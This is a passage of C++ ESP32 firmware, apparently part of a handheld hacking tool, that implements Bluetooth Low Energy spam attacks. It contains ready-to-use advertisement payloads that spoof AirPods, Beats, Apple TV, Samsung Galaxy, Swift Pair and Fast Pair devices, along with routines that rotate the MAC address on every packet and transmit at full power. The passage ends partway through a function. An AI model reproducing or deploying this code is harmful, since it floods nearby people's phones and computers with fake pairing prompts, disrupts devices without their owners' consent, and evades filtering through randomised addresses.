// BluetoothAttacks.cpp
// BLE attacks run on a FreeRTOS background task (core 0) so the UI never freezes.
// The UI thread only reads atomic counters â€” no blocking calls on tick().

#include "BluetoothAttacks.h"

#include <NimBLEDevice.h>
#include "BluetoothTools.h"
#include "radio/RadioManager.h"
#include <esp_bt.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <Arduino.h>
#include <freertos/FreeRTOS.h>
#include <freertos/task.h>

namespace skull {

// ==================== TASK CONTROL ====================
enum class BleAttackType : uint8_t {
  None = 0,
  SourApple,
  SwiftPair,
  SwiftPairMessage,
  Samsung,
  BeaconSpam,
  SpamAll,
  Spoofer,
};

static volatile BleAttackType  gActiveAttack    = BleAttackType::None;
static volatile bool           gTaskRunning     = false;
static volatile bool           gTaskStarting    = false;
static volatile bool           gTaskStartupOk   = false;
static volatile int            gSpooferDevice   = 0;
static volatile int            gSourAppleIdx    = 0;
static volatile int            gSpamAllMode     = 0;
static TaskHandle_t            gTaskHandle      = nullptr;
static SemaphoreHandle_t       gTaskStartSem    = nullptr;

static portMUX_TYPE            gSwiftPairMux  = portMUX_INITIALIZER_UNLOCKED;
static char                    gSwiftPairMessage[33] = "SwiftPair Msg";

// Swift Pair Message UI state is independent from the per-task packet counter.
// The worker task publishes state only; the UI task owns all display updates.
static portMUX_TYPE            gSwiftPairMessageCounterMux = portMUX_INITIALIZER_UNLOCKED;
static uint32_t                gSwiftPairMessageSuccessfulSends = 0;
static bool                    gSwiftPairMessageSendInProgress = false;
static bool                    gSwiftPairMessageLastSendSucceeded = true;
static bool                    gSwiftPairMessageCounterUpdated = false;

static void publishSwiftPairMessageState(bool inProgress, bool succeeded,
                                         bool incrementSuccessfulSends) {
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  gSwiftPairMessageSendInProgress = inProgress;
  gSwiftPairMessageLastSendSucceeded = succeeded;
  if (incrementSuccessfulSends) ++gSwiftPairMessageSuccessfulSends;
  gSwiftPairMessageCounterUpdated = true;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
}

static bool swiftPairMessageSendIsInProgress() {
  bool value;
  portENTER_CRITICAL(&gSwiftPairMessageCounterMux);
  value = gSwiftPairMessageSendInProgress;
  portEXIT_CRITICAL(&gSwiftPairMessageCounterMux);
  return value;
}

// Beacon spam â€” last device name (shared cross-core via portMUX)
static portMUX_TYPE            gNameMux       = portMUX_INITIALIZER_UNLOCKED;
static char                    gLastBeaconName[24] = "---";

// Packet counter uses portMUX for proper cross-core visibility on ESP32
static portMUX_TYPE            gCounterMux    = portMUX_INITIALIZER_UNLOCKED;
static uint32_t                gPacketsSent   = 0;

static void incrementPackets() {
  portENTER_CRITICAL(&gCounterMux);
  gPacketsSent++;
  portEXIT_CRITICAL(&gCounterMux);
}

static void resetPackets() {
  portENTER_CRITICAL(&gCounterMux);
  gPacketsSent = 0;
  portEXIT_CRITICAL(&gCounterMux);
}

static uint32_t readPackets() {
  uint32_t val;
  portENTER_CRITICAL(&gCounterMux);
  val = gPacketsSent;
  portEXIT_CRITICAL(&gCounterMux);
  return val;
}

// ==================== PAYLOADS ====================
static const uint8_t kSourApplePayloads[][31] = {
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0f,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // AirPods Gen2
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x13,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // AirPods Gen3
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0e,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // AirPods Pro
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x14,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // AirPods Pro2
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0a,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // AirPods Max
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0b,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // PowerBeats Pro
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0c,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Solo Pro
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x09,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Studio3
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x17,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Studio Pro
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x12,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Fit Pro
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x11,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Studio Buds
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x10,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Flex
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x06,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Solo3
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x05,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats X
    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x16,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00}, // Beats Studio Buds+
};
static const int kSourAppleCount = sizeof(kSourApplePayloads) / sizeof(kSourApplePayloads[0]);


// ==================== SPOOFER DEVICE DATABASE ====================
struct SpooferDevice { const char* name; uint8_t payload[31]; uint8_t length; };

static const SpooferDevice kSpooferDevices[] = {
    {"AirPods",           {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x02,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"AirPods Gen 2",     {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0f,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"AirPods Gen 3",     {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x13,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"AirPods Pro",       {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0e,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"AirPods Pro 2",     {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x14,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"AirPods Max",       {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0a,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"PowerBeats Pro",    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0b,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Solo Pro",    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0c,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Studio 3",    {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x09,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Studio Pro",  {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x17,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Fit Pro",     {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x12,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Studio Buds", {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x11,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Flex",        {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x10,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats Solo 3",      {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x06,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Beats X",           {0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x05,0x20,0x75,0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},31},
    {"Apple TV Setup",    {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc1,0x01,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV Pair",     {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc1,0x06,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV New User", {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc1,0x20,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV AppleID",  {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc1,0x2b,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV Audio",    {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x19,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV Homekit",  {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x0d,0x60,0x4c,0x95,0x00,0x00,0x00,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV Keyboard", {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc1,0x13,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Apple TV Network",  {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x27,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"HomePod Setup",     {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x0b,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Setup New iPhone",  {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x09,0x60,0x4c,0x95,0x01,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"Transfer Number",   {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x02,0x60,0x4c,0x95,0x01,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    {"TV Color Balance",  {0x16,0xff,0x4c,0x00,0x04,0x04,0x2a,0x00,0x00,0x00,0x0f,0x05,0xc0,0x1e,0x60,0x4c,0x95,0x00,0x00,0x10,0x00,0x00,0x00,0,0,0,0,0,0,0,0},23},
    // SwiftPair/Microsoft (25 bytes used, padded to 31)
    // SwiftPair: [len][0xFF][0x06][0x00][0x03][0x00][0x80][UTF-16LE name]
    // "Swift" 5 chars: 7hdr + 10name = 17 bytes, len=0x10(16)
    {"SwiftPair Generic", {0x10,0xff,0x06,0x00,0x03,0x00,0x80,0x53,0x00,0x77,0x00,0x69,0x00,0x66,0x00,0x74,0x00,0,0,0,0,0,0,0,0,0,0,0,0,0,0},17},
    // "Surf Buds" 9 chars: 7+18=25, len=0x18(24)
    {"Surface Buds",      {0x18,0xff,0x06,0x00,0x03,0x00,0x80,0x53,0x00,0x75,0x00,0x72,0x00,0x66,0x00,0x20,0x00,0x42,0x00,0x75,0x00,0x64,0x00,0x73,0x00,0,0,0,0,0,0},25},
    // "Surf Hds" 8 chars: 7+16=23, len=0x16(22)
    {"Surface Headphones",{0x16,0xff,0x06,0x00,0x03,0x00,0x80,0x53,0x00,0x75,0x00,0x72,0x00,0x66,0x00,0x20,0x00,0x48,0x00,0x64,0x00,0x73,0x00,0,0,0,0,0,0,0,0},23},
    // "Xbox" 4 chars: 7+8=15, len=0x0e(14)
    {"Xbox Controller",   {0x0e,0xff,0x06,0x00,0x03,0x00,0x80,0x58,0x00,0x62,0x00,0x6f,0x00,0x78,0x00,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0},15},
    {"Galaxy Buds",       {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x01,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},27},
    {"Galaxy Buds+",      {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x02,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},27},
    {"Galaxy Buds Pro",   {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x03,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},27},
    {"Galaxy Buds 2",     {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x04,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},27},
    {"Galaxy Buds 2 Pro", {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x05,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},27},
    {"Galaxy Watch",      {0x1a,0xff,0x75,0x00,0x01,0x00,0x02,0x00,0x01,0x06,0x00,0x03,0x00,0x43,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00},27},
    // Fast Pair service data spoof devices
    {"Pixel Buds A",      {0x02,0x0a,0x00,0x03,0x03,0x2c,0xfe,0x06,0x16,0x2c,0xfe,0x8b,0x66,0xab},14},
    {"Fast Pair Device",  {0x02,0x0a,0x00,0x03,0x03,0x2c,0xfe,0x06,0x16,0x2c,0xfe,0x06,0xae,0x20},14},
    {"Galaxy S23 Ultra",  {0x02,0x0a,0x00,0x03,0x03,0x2c,0xfe,0x06,0x16,0x2c,0xfe,0x05,0x77,0xb1},14},
    {"Sony XM5",          {0x02,0x0a,0x00,0x03,0x03,0x2c,0xfe,0x06,0x16,0x2c,0xfe,0x0e,0x30,0xc3},14},
};
static const int kSpooferCount = sizeof(kSpooferDevices) / sizeof(kSpooferDevices[0]);


// ==================== BACKGROUND TASK ====================
// All blocking BLE calls (deinit/init/delay) happen here on core 0.
// The UI thread (core 1) only reads gPacketsSent — never blocks.

static bool randomizeMac(const char* tag = "BLE") {
  // NimBLEDevice::setOwnAddr() sends an HCI command immediately. Calling it
  // before RadioManager has initialized the BLE host dereferences a deleted
  // transport semaphore and triggers the xQueueSemaphoreTake assertion seen in
  // the hardware log. Rotate identity only while the host is alive and while
  // advertising is stopped.
  if (!skull::radio::bleStackInitialized()) {
    Serial.printf("[BLE-ATK] %s MAC rotation refused: BLE host OFF\n",
                  tag != nullptr ? tag : "BLE");
    return false;
  }

  if (skull::radio::bleAdvertiserExists() &&
      skull::radio::bleAdvertiserIsAdvertising()) {
    skull::radio::bleAdvertiserStop();
    vTaskDelay(pdMS_TO_TICKS(10));
  }
  skull::radio::bleAdvertiserReset();

  uint8_t mac[6];
  for (int i = 0; i < 6; ++i) mac[i] = static_cast<uint8_t>(esp_random());
  // Preserve the address format already proven by the project: random static,
  // locally administered, and unicast.
  mac[0] = static_cast<uint8_t>((mac[0] & 0xFEU) | 0xC2U);
  skull::radio::bleSetOwnAddrType(BLE_OWN_ADDR_RANDOM);
  skull::radio::bleSetOwnAddr(mac, BLE_ADDR_RANDOM);
  vTaskDelay(pdMS_TO_TICKS(12));

  Serial.printf("[BLE-ATK] %s MAC=%02X:%02X:%02X:%02X:%02X:%02X\n",
                tag != nullptr ? tag : "BLE",
                mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  return true;
}

static void ensureTaskSync() {
  if (gTaskStartSem == nullptr) gTaskStartSem = xSemaphoreCreateBinary();
}

static void setPower() {
  skull::radio::bleSetPower(ESP_PWR_LVL_P9);
}

static void prepareAdvertisingSession(bool enableScanResponse, bool nonConnectable = false) {
  skull::radio::bleAdvertiserReset();
  skull::radio::bleAdvertiserEnableScanResponse(enableScanResponse);
  skull::radio::bleAdvertiserSetConnectableMode(
      nonConnectable ? BLE_GAP_CONN_MODE_NON : BLE_GAP_CONN_MODE_UND);
  skull::radio::bleAdvertiserSetDiscoverableMode(BLE_GAP_DISC_MODE_GEN);
}



static bool runAdvertisingBurst(uint32_t dwellMs, const char* tag) {
  if (!skull::radio::bleAdvertiserExists()) return false;
  if (!skull::radio::bleAdvertiserStart()) {
    Serial.printf("[BLE-ATK] %s advertiser start failed // %s\n",
                  tag != nullptr ? tag : "BLE", skull::radio::lastTransitionLog());
    skull::radio::bleAdvertiserStop();
    skull::radio::bleAdvertiserReset();
    vTaskDelay(pdMS_TO_TICKS(25));
    return false;
  }
  vTaskDelay(pdMS_TO_TICKS(dwellMs));
  skull::radio::bleAdvertiserStop();
  return true;
}

// Swift Pair is intentionally kept byte-for-byte compatible with the proven
// V1 transmitter. The only change is that bytes 7..24 contain sanitized ASCII
// instead of random binary data, so Windows receives a readable name.
//
// V1 packet: [0x18][0xFF][0x06][0x00][0x03][0x00][0x80][18 data bytes]
// V1 timing: 20 ms advertising interval, 160 ms spam burst, 200 ms one-shot.
static constexpr uint16_t kSwiftPairAdvIntervalUnits = 32;  // 32 * 0.625 ms = 20 ms
static constexpr uint32_t kSwiftPairSpamBurstMs = 160;
static constexpr uint32_t kSwiftPairInterBurstGapMs = 20;
static constexpr uint32_t kSwiftPairSingleSendBurstMs = 200;
static constexpr uint32_t kBleClickSendMs = 150;
static constexpr size_t kSwiftPairV1PayloadLength = 25;
static constexpr size_t kSwiftPairV1NameLength = 18;

static bool ensureAttackBleHost();

static void generateRandomStaticMac(uint8_t mac[6]) {
  for (int i = 0; i < 6; ++i) mac[i] = static_cast<uint8_t>(esp_random());
  mac[0] = static_cast<uint8_t>((mac[0] & 0xFEU) | 0xC2U);
}

static void buildV1SwiftPairPayload(const char* text,
                                    uint8_t payload[kSwiftPairV1PayloadLength],
                                    char printableName[kSwiftPairV1NameLength + 1]) {
  static constexpr uint8_t kHeader[7] = {
      0x18, 0xFF, 0x06, 0x00, 0x03, 0x00, 0x80};

  memcpy(payload, kHeader, sizeof(kHeader));
  memset(payload + sizeof(kHeader), ' ', kSwiftPairV1NameLength);
  memset(printableName, 0, kSwiftPairV1NameLength + 1);

  const char* source = (text != nullptr && text[0] != '\0') ? text : "Swift Pair";
  size_t written = 0;
  while (source[written] != '\0' && written < kSwiftPairV1NameLength) {
    const uint8_t value = static_cast<uint8_t>(source[written]);
    const char clean = (value >= 0x20U && value <= 0x7EU)
                           ? static_cast<char>(value)
                           : '?';
    payload[7 + written] = static_cast<uint8_t>(clean);
    printableName[written] = clean;
    ++written;
  }

  // Spaces preserve V1's fixed 25-byte AD structure without producing the
  // replacement-character corruption caused by arbitrary binary bytes.
  while (written > 0 && printableName[written - 1] == ' ') {
    printableName[--written] = '\0';
  }
  if (printableName[0] == '\0') {
    memcpy(payload + 7, "Swift Pair", 10);
    std::snprintf(printableName, kSwiftPairV1NameLength + 1, "%s", "Swift Pair");
  }
}

static bool reinitializeSwiftPairIdentity(const char* tag, uint8_t mac[6]) {
  generateRandomStaticMac(mac);

  // This RadioManager path now mirrors V1's exact deinit(15 ms)->init->address
  // lifecycle while keeping V2's ownership and cached pointers synchronized.
  if (!skull::radio::reinitializeBleForOwner(mac)) {
    Serial.printf("[BLE-ATK] %s V1 identity reinit FAILED // %s\n",
                  tag != nullptr ? tag : "SwiftPair",
                  skull::radio::lastTransitionLog());
    return false;
  }

  setPower();
  Serial.printf("[BLE-ATK] %s V1 MAC=%02X:%02X:%02X:%02X:%02X:%02X\n",
                tag != nullptr ? tag : "SwiftPair",
                mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
  return true;
}

static bool sendSwiftPairTextOnce(const char* text, uint32_t dwellMs,
                                  const char* tag) {
  uint8_t mac[6] = {};
  if (!reinitializeSwiftPairIdentity(tag, mac)) return false;

  uint8_t payload[kSwiftPairV1PayloadLength] = {};
  char printableName[kSwiftPairV1NameLength + 1] = {};
  buildV1SwiftPairPayload(text, payload, printableName);

  NimBLEAdvertisementData advertisement;
  advertisement.addData(payload, kSwiftPairV1PayloadLength);

  // A reinitialized host provides a new advertiser, exactly as in V1. Do not
  // reset/rebuild it through the generic V2 session helper before this send.
  if (!skull::radio::bleAdvertiserExists()) {
    Serial.printf("[BLE-ATK] %s V1 advertiser missing\n",
                  tag != nullptr ? tag : "SwiftPair");
    return false;
  }
  skull::radio::bleAdvertiserSetMinInterval(kSwiftPairAdvIntervalUnits);
  skull::radio::bleAdvertiserSetMaxInterval(kSwiftPairAdvIntervalUnits);
  if (!skull::radio::bleAdvertiserSetData(advertisement)) {
    Serial.printf("[BLE-ATK] %s V1 payload rejected\n",
                  tag != nullptr ? tag : "SwiftPair");
    return false;
  }

  Serial.printf(
      "[BLE-ATK] %s V1-EXACT raw=18FF0600030080 name=\"%s\" "
      "len=25 interval=20ms burst=%lums\n",
      tag != nullptr ? tag : "SwiftPair", printableName,
      static_cast<unsigned long>(dwellMs));

  return runAdvertisingBurst(dwellMs, tag != nullptr ? tag : "SwiftPair");
}

static bool bleInit() {
  if (!skull::radio::ensureBleHost()) {
    Serial.println("[BLE-ATK] ERROR: NimBLEDevice::init failed");
    return false;
  }
  if (skull::radio::bleScannerExists() && skull::radio::bleScannerIsScanning()) {
    skull::radio::bleScannerStop();
    vTaskDelay(pdMS_TO_TICKS(30));
  }
  if (skull::radio::bleScannerExists()) skull::radio::bleScannerClearResults();
  if (skull::radio::bleAdvertiserExists() && skull::radio::bleAdvertiserIsAdvertising()) {
    skull::radio::bleAdvertiserStop();
  }
  skull::radio::bleAdvertiserReset();
  vTaskDelay(pdMS_TO_TICKS(30));
  setPower();

  Serial.println("[BLE-ATK] BLE initialized for attack");
  return true;
}

// For Apple TV/HomePod (fixed=true): advertise non-connectable continuously without reinit per packet
static bool ensureAttackBleHost() {
  if (!skull::radio::bleStackInitialized() && !skull::radio::ensureBleHost()) {
    Serial.println("[BLE-ATK] ERROR: BLE init failed");
    return false;
  }
  setPower();
  return true;
}

static void sendPacket(const uint8_t* data, size_t len, uint32_t dwellMs, bool nonConnectable = false) {
  if (!ensureAttackBleHost()) return;
  setPower();
  if (!randomizeMac("adv")) return;

  NimBLEAdvertisementData adv;
  adv.addData(data, len);
  if (!skull::radio::bleAdvertiserExists()) return;
  prepareAdvertisingSession(false, nonConnectable);
  skull::radio::bleAdvertiserSetMinInterval(32);
  skull::radio::bleAdvertiserSetMaxInterval(32);
  skull::radio::bleAdvertiserSetData(adv);
  skull::radio::bleAdvertiserStart();
  vTaskDelay(pdMS_TO_TICKS(dwellMs));
  skull::radio::bleAdvertiserStop();
  incrementPackets();
  uint32_t count = readPackets();
  if (count % 5 == 0) {
    Serial.printf("[BLE-ATK] Packets sent: %lu\n", (unsigned long)count);
  }
}

static void sendPacketWithScanResponse(const uint8_t* data, size_t len,
                                       const char* scanName,
                                       uint32_t dwellMs,
                                       bool nonConnectable = false) {
  if (!ensureAttackBleHost()) return;
  setPower();
  if (!randomizeMac("scan-rsp adv")) return;

  NimBLEAdvertisementData adv;
  adv.addData(data, len);
  // Add name to advertisement data as well (AD type 0x08 = Complete Local Name)
  if (scanName != nullptr && strlen(scanName) > 0) {
    adv.setName(scanName);
  }
  
  NimBLEAdvertisementData scan;
  if (scanName != nullptr && strlen(scanName) > 0) {
    scan.setName(scanName);
  }
  scan.setFlags(0x06);

  skull::radio::bleSetDeviceName(scanName);
  if (!skull::radio::bleAdvertiserExists()) return;
  prepareAdvertisingSession(true, nonConnectable);
  skull::radio::bleAdvertiserSetMinInterval(32);
  skull::radio::bleAdvertiserSetMaxInterval(32);
  skull::radio::bleAdvertiserSetData(adv);
  skull::radio::bleAdvertiserSetScanResponseData(scan);
  skull::radio::bleAdvertiserStart();
  vTaskDelay(pdMS_TO_TICKS(dwellMs));
  skull::radio::bleAdvertiserStop();
  incrementPackets();
  uint32_t count = readPackets();
  if (count % 5 == 0) {
    Serial.printf("[BLE-ATK] Packets sent: %lu\n", (unsigned long)count);
  }
}

static void randomizeBytes(uint8_t* buf, int from, int to) {
  for (int i = from; i < to; i++) buf[i] = (uint8_t)esp_random();
}

// New function to generate random funny names
static void generateRandomFunnyName(char* buffer, size_t bufferSize) {
  const char* adjectives[] = {
    "Silly", "Wacky", "Bouncy", "Giggly", "Fluffy", "Dizzy", "Goofy", "Zany", "Quirky", "Jolly"
  };
  const char* nouns[] = {
    "Gadget", "Widget", "Thingy", "Doodad", "Gizmo", "Furball", "Blob", "Noodle", "Pants", "Snoot"
  };
  const int numAdjectives = sizeof(adjectives) / sizeof(adjectives[0]);
  const int numNouns = sizeof(nouns) / sizeof(nouns[0]);

  const char* adj = adjectives[esp_random() % numAdjectives];
  const char* noun = nouns[esp_random() % numNouns];

  std::snprintf(buffer, bufferSize, "%s %s", adj, noun);
}



void setSwiftPairMessage(const char* message) {
  if (message == nullptr || message[0] == '\0') {
    // Never allow blank - use default
    portENTER_CRITICAL(&gSwiftPairMux);
    std::snprintf(gSwiftPairMessage, sizeof(gSwiftPairMessage), "%s", "Swift Pair");
    portEXIT_CRITICAL(&gSwiftPairMux);
    return;
  }
  portENTER_CRITICAL(&gSwiftPairMux);
